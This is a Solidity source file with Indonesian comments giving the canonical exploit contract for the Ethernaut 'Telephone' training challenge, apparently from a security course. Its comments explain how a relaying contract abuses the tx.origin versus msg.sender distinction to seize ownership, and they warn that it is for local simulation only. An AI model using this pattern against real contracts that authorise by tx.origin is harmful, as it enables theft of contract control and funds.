// SPDX-License-Identifier: MIT
// ============================================================
// Attacker.sol — kontrak perantara untuk Ethernaut Telephone
// Bounty-Security Hari-1, Lesson 6 Ronde 2 (Smart Contract & Web3)
// ============================================================
// Pola ini persis solusi kanonis Ethernaut Level 4 (lihat
// walkthrough dev.to stermi / blog Tellico / forem nvnx):
// satu fungsi yang meneruskan panggilan ke Telephone.changeOwner
// dengan msg.sender (EOA penyerang) sebagai _owner.
//
// MENGAPA INI BEKERJA: saat EOA penyerang memanggil attack(),
// di dalam Attacker: tx.origin == msg.sender == EOA penyerang.
// Saat Attacker memanggil Telephone.changeOwner, EVM membuat
// message call baru: tx.origin TETAP EOA penyerang, tetapi
// msg.sender BERUBAH menjadi alamat kontrak Attacker. Di dalam
// changeOwner, tx.origin != msg.sender menjadi true, dan owner
// ditulis ke _owner (= EOA penyerang).
//
// Hanya SATU fungsi — tidak ada fallback/receive yang dibutuhkan,
// karena serangannya bukan reentrancy melainkan pemalsuan
// identitas lewat tx.origin.
//
// PERINGATAN: kontrak latihan saja, simulasi lokal
// (simulate_telephone.py). Jangan deploy ke mainnet/testnet.
// ============================================================
pragma solidity ^0.8.20;

interface ITelephone {
    function changeOwner(address _owner) external;
}

contract Attacker {
    // Satu fungsi: panggil Telephone.changeOwner dengan
    // msg.sender (EOA yang memanggil attack) sebagai owner baru.
    function attack(address _telephone) external {
        ITelephone(_telephone).changeOwner(msg.sender);
    }
}
